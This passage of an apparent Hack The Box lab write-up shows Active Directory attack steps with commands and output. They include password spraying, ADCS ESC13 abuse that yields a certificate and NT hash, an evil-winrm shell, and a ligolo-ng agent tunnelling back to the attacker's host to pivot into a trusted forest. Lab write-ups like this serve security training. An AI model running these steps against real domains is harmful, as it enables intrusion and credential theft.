        "ping.htb/Policies/{1CC74A36-56D8-47EE-8466-FBED8D4A44A5}/GPT.INI": {
            "atime_epoch": "2026-02-03 09:34:37",
            "ctime_epoch": "2026-02-03 09:23:19",
            "mtime_epoch": "2026-02-03 09:34:37",
            "size": "59 B"
        },
        "ping.htb/Policies/{1CC74A36-56D8-47EE-8466-FBED8D4A44A5}/Machine/Microsoft/Windows NT/SecEdit/GptTmpl.inf": {
            "atime_epoch": "2026-02-03 09:34:37",
            "ctime_epoch": "2026-02-03 09:23:51",
            "mtime_epoch": "2026-02-03 09:34:37",
            "size": "946 B"
        },
        "ping.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/GPT.INI": {
            "atime_epoch": "2025-06-16 12:43:22",
            "ctime_epoch": "2025-06-16 12:36:10",
            "mtime_epoch": "2025-06-16 12:43:22",
            "size": "22 B"
        },
        "ping.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf": {
            "atime_epoch": "2025-06-16 12:36:10",
            "ctime_epoch": "2025-06-16 12:36:10",
            "mtime_epoch": "2025-06-16 12:36:15",
            "size": "1.07 KB"
        },
        "ping.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Registry.pol": {
            "atime_epoch": "2025-06-16 12:43:22",
            "ctime_epoch": "2025-06-16 12:43:22",
            "mtime_epoch": "2025-06-16 12:43:22",
            "size": "2.72 KB"
        },
        "ping.htb/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/GPT.INI": {
            "atime_epoch": "2026-02-03 09:30:59",
            "ctime_epoch": "2025-06-16 12:36:10",
            "mtime_epoch": "2026-02-03 09:30:59",
            "size": "22 B"
        },
        "ping.htb/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf": {
            "atime_epoch": "2026-02-03 09:30:59",
            "ctime_epoch": "2025-06-16 12:36:10",
            "mtime_epoch": "2026-02-03 09:30:59",
            "size": "3.85 KB"
        }
    }
}[ble:
```

we can use bloodhound to map the given users  `ACL` to see if we have any privelge
for that we need to generate TGT because bloodhound uses `ldap` to query and collect the data
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 10.129.104.40 -u "c.roberts" -p "AssumedBreach123" -k --generate-tgt /home/penguin/OSCP/PingPong/c.roberts
SMB         10.129.104.40   445    dc1              [*]  x64 (name:dc1) (domain:ping.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.104.40   445    dc1              [+] ping.htb\c.roberts:AssumedBreach123 
SMB         10.129.104.40   445    dc1              [+] TGT saved to: /home/penguin/OSCP/PingPong/c.roberts.ccache
SMB         10.129.104.40   445    dc1              [+] Run the following command to use the TGT: export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.roberts.ccache
```

then we cane export the `TGT` in our disk 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.roberts.ccache
```
we can verify it by `klist`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:/home/penguin/OSCP/PingPong/c.roberts.ccache
Default principal: c.roberts@PING.HTB

Valid starting     Expires            Service principal
11/22/26 08:16:36  11/22/26 18:16:36  krbtgt/PING.HTB@PING.HTB
        renew until 11/23/26 08:16:36
```

After that we can use bloodhound hound to collect the data to map the users ACL
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ bloodhound-ce-python -u c.roberts  -k -no-pass  -d ping.htb  -ns 10.129.104.40  -c All
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: ping.htb
INFO: Using TGT from cache
INFO: Found TGT with correct principal in ccache file.
INFO: Connecting to LDAP server: dc1.ping.htb
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to GC LDAP server: dc1.ping.htb
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Connecting to LDAP server: dc1.ping.htb
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Found 27 users
INFO: Found 57 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 1 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: dc1.ping.htb
INFO: Done in 00M 22S
```

![PingPong screenshot 01](../../assets/images/pingpong-01.png)

nothing specific for the user other than being in `IT` group
we can try to password with users collected
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 10.129.104.40 -u "c.roberts" -p "AssumedBreach123" -k --users-export username.txt
SMB         10.129.104.40   445    dc1              [*]  x64 (name:dc1) (domain:ping.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.104.40   445    dc1              [+] ping.htb\c.roberts:AssumedBreach123 
SMB         10.129.104.40   445    dc1              -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.129.104.40   445    dc1              Administrator                 2026-02-03 09:42:36 0       Built-in account for administering the computer/domain 
SMB         10.129.104.40   445    dc1              Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.129.104.40   445    dc1              krbtgt                        2025-06-16 11:36:47 0       Key Distribution Center Service Account 
SMB         10.129.104.40   445    dc1              M.Russell                     2025-12-28 08:14:51 0       IT manager 
SMB         10.129.104.40   445    dc1              G.Lorents                     2025-12-28 08:14:51 0       IT Support Specialist 
SMB         10.129.104.40   445    dc1              Z.Iskam                       2025-12-28 08:14:51 0       IT Director 
SMB         10.129.104.40   445    dc1              M.Wallace                     2025-12-28 08:14:51 0       Assurance Tester 
SMB         10.129.104.40   445    dc1              P.Paul                        2025-12-28 08:14:52 0       Security Specialist 
SMB         10.129.104.40   445    dc1              A.Gordon                      2025-12-28 08:14:52 0       Network Engineer 
SMB         10.129.104.40   445    dc1              P.Klain                       2025-12-28 08:14:52 0       Senior IT Technician 
SMB         10.129.104.40   445    dc1              C.Roberts                     2025-12-28 08:14:52 0       Junior IT Technician 
SMB         10.129.104.40   445    dc1              S.Zhoski                      2026-01-17 14:42:20 0        
SMB         10.129.104.40   445    dc1              R.Miller                      2026-01-17 14:42:20 0        
SMB         10.129.104.40   445    dc1              A.Adam                        2026-01-17 14:42:20 0        
SMB         10.129.104.40   445    dc1              R.Robins                      2026-01-17 14:42:20 0        
SMB         10.129.104.40   445    dc1              P.Pollek                      2026-01-17 14:42:20 0        
SMB         10.129.104.40   445    dc1              O.Plinski                     2026-01-17 14:42:20 0        
SMB         10.129.104.40   445    dc1              V.Vodomir                     2026-01-17 14:42:21 0        
SMB         10.129.104.40   445    dc1              D.MacKenzie                   2026-01-17 14:42:21 0        
SMB         10.129.104.40   445    dc1              P.Vandeval                    2026-01-17 14:42:21 0        
SMB         10.129.104.40   445    dc1              T.Yang                        2026-01-17 14:42:21 0        
SMB         10.129.104.40   445    dc1              N.Neri                        2026-01-17 14:42:21 0        
SMB         10.129.104.40   445    dc1              W.Williams                    2026-01-17 14:42:21 0        
SMB         10.129.104.40   445    dc1              K.Podroski                    2026-01-17 14:42:21 0        
SMB         10.129.104.40   445    dc1              G.James                       2026-01-17 14:42:21 0        
SMB         10.129.104.40   445    dc1              [*] Enumerated 25 local users: PING
SMB         10.129.104.40   445    dc1              [*] Writing 25 local users to username.txt
```

Sprayed the password using NXC which doesnt seems to be : (  hit on any other user
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 10.129.104.40 -u "username.txt" -p "AssumedBreach123" -k --continue-on-success 
SMB         10.129.104.40   445    dc1              [*]  x64 (name:dc1) (domain:ping.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.104.40   445    dc1              [-] ping.htb\Administrator:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\Guest:AssumedBreach123 KDC_ERR_CLIENT_REVOKED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\krbtgt:AssumedBreach123 KDC_ERR_CLIENT_REVOKED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\M.Russell:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\G.Lorents:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\Z.Iskam:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\M.Wallace:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\P.Paul:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\A.Gordon:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\P.Klain:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [+] ping.htb\C.Roberts:AssumedBreach123 
SMB         10.129.104.40   445    dc1              [-] ping.htb\S.Zhoski:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\R.Miller:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\A.Adam:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\R.Robins:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\P.Pollek:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\O.Plinski:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\V.Vodomir:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\D.MacKenzie:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\P.Vandeval:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\T.Yang:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\N.Neri:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\W.Williams:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\K.Podroski:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
SMB         10.129.104.40   445    dc1              [-] ping.htb\G.James:AssumedBreach123 KDC_ERR_PREAUTH_FAILED 
```

### AsrepRoasting
Nothing specifc on asreproasting
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap 10.129.104.40 -u "c.roberts" -p "AssumedBreach123" -k --asreproast output.txt
LDAP        10.129.104.40   389    DC1              [*] None (name:DC1) (domain:ping.htb) (signing:None) (channel binding:Never) (NTLM:False)
LDAP        10.129.104.40   389    DC1              [+] ping.htb\c.roberts:AssumedBreach123 
LDAP        10.129.104.40   389    DC1              No entries found!
```

### Kerberoasting

Nothing specifc on kerberoasting
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap 10.129.104.40 -u "c.roberts" -p "AssumedBreach123" -k --kerberoasting output.txt
LDAP        10.129.104.40   389    DC1              [*] None (name:DC1) (domain:ping.htb) (signing:None) (channel binding:Never) (NTLM:False)
LDAP        10.129.104.40   389    DC1              [+] ping.htb\c.roberts:AssumedBreach123 
LDAP        10.129.104.40   389    DC1              [*] Skipping disabled account: krbtgt
LDAP        10.129.104.40   389    DC1              [*] Total of records returned 0
```

## ADCS

since ldap and ntlm signing is enabled so we can cancel that out from our checklist,
lets use `certipy` to enumerate the vulnerable certificate
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ certipy-ad find -u "c.roberts@ping.htb" -k -no-pass -dc-ip "10.129.104.40" -target dc1.ping.htb  -vulnerable -stdout 
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 35 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 13 enabled certificate templates
[*] Finding issuance policies
[*] Found 20 issuance policies
[*] Found 1 OID linked to a template
[*] Retrieving CA configuration for 'ping-DC1-CA' via RRP
[-] Failed to connect to remote registry: [Errno Connection error (192.168.2.1:445)] timed out
[-] Use -debug to print a stacktrace
[!] Failed to get CA configuration for 'ping-DC1-CA' via RRP: 'NoneType' object has no attribute 'request'
[!] Use -debug to print a stacktrace
[!] Could not retrieve configuration for 'ping-DC1-CA'
[*] Checking web enrollment for CA 'ping-DC1-CA' @ 'dc1.ping.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : ping-DC1-CA
    DNS Name                            : dc1.ping.htb
    Certificate Subject                 : CN=ping-DC1-CA, DC=ping, DC=htb
    Certificate Serial Number           : 6F8E726EEFA64B894CE82D498BC27632
    Certificate Validity Start          : 2026-04-20 18:54:41+00:00
    Certificate Validity End            : 2126-04-20 19:04:41+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Unknown
    Request Disposition                 : Unknown
    Enforce Encryption for Requests     : Unknown
    Active Policy                       : Unknown
    Disabled Extensions                 : Unknown
Certificate Templates
  0
    Template Name                       : TemporaryWinRM
    Display Name                        : Temporary WinRM
    Certificate Authorities             : ping-DC1-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-12-23T17:19:28+00:00
    Template Last Modified              : 2025-12-27T21:12:15+00:00
    Issuance Policies                   : 1.3.6.1.4.1.311.21.8.5808481.4086498.12600997.2067446.8927163.214.489503.1996623
    Linked Groups                       : CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb
    Permissions
      Enrollment Permissions
        Enrollment Rights               : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : PING.HTB\Administrator
        Full Control Principals         : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Owner Principals          : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Dacl Principals           : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Property Enroll           : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
    [+] User Enrollable Principals      : PING.HTB\Domain Users
    [!] Vulnerabilities
      ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb'.
```

it seems like vulnerable to `ESC13` 
> reference - https://bloodhound.specterops.io/resources/edges/adcs-esc13

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ certipy-ad req -u 'c.roberts'  -k -no-pass -ca ping-DC1-CA  -target dc1.ping.htb  -template TemporaryWinRM
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[!] DC host (-dc-host) not specified and Kerberos authentication is used. This might fail
[!] DNS resolution failed: The DNS query name does not exist: dc1.ping.htb.
[!] Use -debug to print a stacktrace
[!] DNS resolution failed: The DNS query name does not exist: PING.HTB.
[!] Use -debug to print a stacktrace
[*] Requesting certificate via RPC
[*] Request ID is 20
[*] Successfully requested certificate
[*] Got certificate with UPN 'C.Roberts@ping.htb'
[*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-2617'
[*] Saving certificate and private key to 'c.roberts.pfx'
[*] Wrote certificate and private key to 'c.roberts.pfx'
```

then we can Request a ticket granting ticket (TGT)

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ certipy-ad auth -pfx c.roberts.pfx -domain ping.htb -dc-ip 10.129.104.40
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'C.Roberts@ping.htb'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-2617'
[*] Using principal: 'c.roberts@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'c.roberts.ccache'
File 'c.roberts.ccache' already exists. Overwrite? (y/n - saying no will save with a unique filename): n
[*] Wrote credential cache to 'c.roberts_1b24d927-3a7c-4f5e-b553-1a28dfa808b9.ccache'
[*] Trying to retrieve NT hash for 'c.roberts'
[*] Got hash for 'c.roberts@ping.htb': aad3b435b51404eeaad3b435b51404ee:2475be69d40e815588a85fd89c7a439d
```

but to access winrm we need to configure our `krb.conf` file

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 10.129.104.40 -u "c.roberts" -p "AssumedBreach123" -k --generate-krb5-file krb5.conf
SMB         10.129.104.40   445    dc1              [*]  x64 (name:dc1) (domain:ping.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.104.40   445    dc1              [+] krb5 conf saved to: krb5.conf
SMB         10.129.104.40   445    dc1              [+] Run the following command to use the conf file: export KRB5_CONFIG=krb5.conf
SMB         10.129.104.40   445    dc1              [+] ping.htb\c.roberts:AssumedBreach123 

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ sudo cp krb5.conf /etc/krb5.conf
```

then we can authenticate to winrm
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ evil-winrm -i dc1.ping.htb -r ping.htb
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\C.Roberts\Documents> hostname
dc1
*Evil-WinRM* PS C:\Users\C.Roberts\Documents> 
```
## Enumerating from winrm

```bas
*Evil-WinRM* PS C:\Users> whoami /all

USER INFORMATION
----------------

User Name      SID
============== =============================================
ping\c.roberts S-1-5-21-750635624-2058721901-1932338391-2617


GROUP INFORMATION
-----------------

Group Name                                  Type             SID                                           Attributes
=========================================== ================ ============================================= ==================================================
Everyone                                    Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access     Alias            S-1-5-32-574                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                        Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users            Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization              Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
PING\TempWinRMAccess                        Group            S-1-5-21-750635624-2058721901-1932338391-2602 Mandatory group, Enabled by default, Enabled group
PING\IT                                     Group            S-1-5-21-750635624-2058721901-1932338391-2618 Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity  Well-known group S-1-18-1                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization Certificate  Well-known group S-1-5-65-1                                    Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Plus Mandatory Level Label            S-1-16-8448


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```
we have added a new group using ESC13 , then we can start enumerating by any other logged on users
```bash
*Evil-WinRM* PS C:\Users\C.Roberts> .\RunasCs.exe Fake Fake qwinsta -l 9

 SESSIONNAME       USERNAME                 ID  STATE   TYPE        DEVICE
>services                                    0  Disc
 console                                     1  Conn
```

no other users in couldnt find much on any other files then  i used bloodhound to see if we miss any other  `ACL` we missied earlier
```bash
*Evil-WinRM* PS C:\Users\C.Roberts> .\SharpHound.exe -c All --zipfilename forest
2026-11-22T01:54:33.9926195-08:00|INFORMATION|This version of SharpHound is compatible with the 4.3.1 Release of BloodHound
2026-11-22T01:54:34.1645267-08:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2026-11-22T01:54:34.1801145-08:00|INFORMATION|Initializing SharpHound at 1:54 AM on 11/22/2026
2026-11-22T01:54:34.3207730-08:00|INFORMATION|[CommonLib LDAPUtils]Found usable Domain Controller for ping.htb : dc1.ping.htb
2026-11-22T01:54:34.4457485-08:00|INFORMATION|Flags: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2026-11-22T01:54:34.6176168-08:00|INFORMATION|Beginning LDAP search for ping.htb
2026-11-22T01:54:34.6645018-08:00|INFORMATION|Producer has finished, closing LDAP channel
2026-11-22T01:54:34.6801088-08:00|INFORMATION|LDAP channel closed, waiting for consumers
2026-11-22T01:55:05.2659065-08:00|INFORMATION|Status: 0 objects finished (+0 0)/s -- Using 36 MB RAM
2026-11-22T01:55:22.5091887-08:00|WARNING|[CommonLib LDAPUtils]LDAP connection is null for filter (objectsid=\01\05\00\00\00\00\00\05\15\00\00\00\22\78\AE\8F\DE\B5\53\B8\1F\7E\8F\7E\50\04\00\00) and domain pong.htb
2026-11-22T01:55:22.5091887-08:00|INFORMATION|Consumers finished, closing output channel
2026-11-22T01:55:22.5560575-08:00|INFORMATION|Output channel closed, waiting for output task to complete
Closing writers
2026-11-22T01:55:22.6847150-08:00|INFORMATION|Status: 119 objects finished (+119 2.479167)/s -- Using 44 MB RAM
2026-11-22T01:55:22.6847150-08:00|INFORMATION|Enumeration finished in 00:00:48.0701234
2026-11-22T01:55:22.7785418-08:00|INFORMATION|Saving cache with stats: 81 ID to type mappings.
 81 name to SID mappings.
 0 machine sid mappings.
 4 sid to domain mappings.
 0 global catalog mappings.
2026-11-22T01:55:22.7785418-08:00|INFORMATION|SharpHound Enumeration Completed at 1:55 AM on 11/22/2026! Happy Graphing!
```

we can download the file using the winrm shell
```Powershell
*Evil-WinRM* PS C:\Users\C.Roberts> download 20261122015522_forest.zip
                                        
Info: Downloading C:\Users\C.Roberts\20261122015522_forest.zip to 20261122015522_forest.zip
                                        
Info: Download successful!
```

other than crossfroes-trust n
![PingPong screenshot 02](../../assets/images/pingpong-02.png)

we can enumerate further on with what all priveliges or misconfiguration we have
```bash
*Evil-WinRM* PS C:\Users\C.Roberts> Get-ADTrust -Filter * | Format-List *
 


Direction               : BiDirectional
DisallowTransivity      : False
DistinguishedName       : CN=pong.htb,CN=System,DC=ping,DC=htb
ForestTransitive        : True
IntraForest             : False
IsTreeParent            : False
IsTreeRoot              : False
Name                    : pong.htb
ObjectClass             : trustedDomain
ObjectGUID              : 9a2b2e25-3586-4896-a661-f1f3c3db71de
SelectiveAuthentication : False
SIDFilteringForestAware : False
SIDFilteringQuarantined : False
Source                  : DC=ping,DC=htb
Target                  : pong.htb
TGTDelegation           : False
TrustAttributes         : 8
TrustedPolicy           :
TrustingPolicy          :
TrustType               : Uplevel
UplevelOnly             : False
UsesAESKeys             : False
UsesRC4Encryption       : False
PropertyNames           : {Direction, DisallowTransivity, DistinguishedName, ForestTransitive...}
AddedProperties         : {}
RemovedProperties       : {}
ModifiedProperties      : {}
PropertyCount           : 23
```

or we can also use nxc to enumerate 

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap dc1.ping.htb -u c.roberts -k --use-kcache --dc-list
LDAP        dc1.ping.htb    389    DC1              [*] None (name:DC1) (domain:PING.HTB) (signing:None) (channel binding:Never) (NTLM:False)
LDAP        dc1.ping.htb    389    DC1              [+] PING.HTB\c.roberts from ccache 
LDAP        dc1.ping.htb    389    DC1              dc1.ping.htb = 192.168.2.1
LDAP        dc1.ping.htb    389    DC1              [+] Found DC in trusted domain: dc2.pong.htb
LDAP        dc1.ping.htb    389    DC1              pong.htb -> Bidirectional -> Forest Transitive
LDAP        dc1.ping.htb    389    DC1              dc2.pong.htb = 192.168.2.2
```

now we can setup-ligolo to port-forward, first we need to setup the interface
```bash
┌──(penguin㉿0X0F)-[~/ligolo]
└─$ sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

Add the subnet
```bash
┌──(penguin㉿0X0F)-[~/ligolo]
└─$ sudo ip route add 192.168.2.0/24 dev ligolo
```

then we can use winrm session to connect to our ligolo
```bash
*Evil-WinRM* PS C:\Users\C.Roberts> .\agent.exe -connect 10.10.17.117:11601 -ignore-cert
agent.exe : time="2026-11-22T02:22:27-08:00" level=warning msg="warning, certificate validation disabled"
    + CategoryInfo          : NotSpecified: (time="2026-11-2...ation disabled":String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
time="2026-11-22T02:22:27-08:00" level=info msg="Connection established" addr="10.10.17.117:11601"
```

```bash
┌──(penguin㉿0X0F)-[~/ligolo]
└─$ ./proxy -selfcert
INFO[0000] Loading configuration file ligolo-ng.yaml    
WARN[0000] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC! 
INFO[0000] Listening on 0.0.0.0:11601                   
INFO[0000] Starting Ligolo-ng Web, API URL is set to: http://127.0.0.1:8081 
    __    _             __                       
   / /   (_)___ _____  / /___        ____  ____ _
  / /   / / __ `/ __ \/ / __ \______/ __ \/ __ `/
 / /___/ / /_/ / /_/ / / /_/ /_____/ / / / /_/ / 
/_____/_/\__, /\____/_/\____/     /_/ /_/\__, /  
        /____/                          /____/   

  Made in France ♥            by @Nicocha30!
  Version: 0.8.2

ligolo-ng » WARN[0000] Ligolo-ng API is experimental, and should be running behind a reverse-proxy if publicly exposed. 
ligolo-ng » 
ligolo-ng » INFO[0161] Agent joined.                                 id=00155d168601 name="PING\\C.Roberts@dc1" remote="10.129.104.40:57494"
ligolo-ng » 
ligolo-ng » session
? Specify a session : 1 - PING\C.Roberts@dc1 - 10.129.104.40:57494 - 00155d168601
[Agent : PING\C.Roberts@dc1] » start
INFO[0166] Starting tunnel to PING\C.Roberts@dc1 (00155d168601) 
[Agent : PING\C.Roberts@dc1] »  
```

then we can use our ligolo interface to start the tunnel
then we can start testing with pinging if its properly setuped or not
```bash
┌──(penguin㉿0X0F)-[~/ligolo]
└─$ ping 192.168.2.2
PING 192.168.2.2 (192.168.2.2) 56(84) bytes of data.
64 bytes from 192.168.2.2: icmp_seq=1 ttl=64 time=73.6 ms
64 bytes from 192.168.2.2: icmp_seq=2 ttl=64 time=90.2 ms
64 bytes from 192.168.2.2: icmp_seq=3 ttl=64 time=90.4 ms
64 bytes from 192.168.2.2: icmp_seq=4 ttl=64 time=91.6 ms
^C
--- 192.168.2.2 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3005ms
rtt min/avg/max/mdev = 73.628/86.451/91.566/7.422 ms
```
also we need to add the new domain name our local host file to resolve
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ cat /etc/hosts | grep -E "ping|pong"
192.168.2.2 pong.htb dc2.pong.htb
10.129.104.40 ping.htb dc1.ping.htb PING.HTB
```
we can enumerate start enumeration : ) using nxc since we are bidirectional trust any user from `dc1` can  enumerate `dc2` 

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap 192.168.2.2  -u c.roberts -k --use-kcache 
LDAP        192.168.2.2     389    DC2              [*] None (name:DC2) (domain:PING.HTB) (signing:None) (channel binding:No TLS cert) (NTLM:False)
LDAP        192.168.2.2     389    DC2              [+] PING.HTB\c.roberts from ccache 
```

then we can start over-again by looking for kerberoasting in on the other domain
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc ldap dc2.pong.htb -u c.roberts --use-kcache --kerberoasting output.txt
LDAP        dc2.pong.htb    389    DC2              [*] None (name:DC2) (domain:PING.HTB) (signing:None) (channel binding:No TLS cert) (NTLM:False)
LDAP        dc2.pong.htb    389    DC2              [+] PING.HTB\c.roberts from ccache 
LDAP        dc2.pong.htb    389    DC2              [*] Skipping disabled account: krbtgt
LDAP        dc2.pong.htb    389    DC2              [*] Total of records returned 1
LDAP        dc2.pong.htb    389    DC2              [*] sAMAccountName: svc_sql, memberOf: [], pwdLastSet: 2026-01-16 14:25:30.915079, lastLogon: 2026-11-22 07:42:00.695573
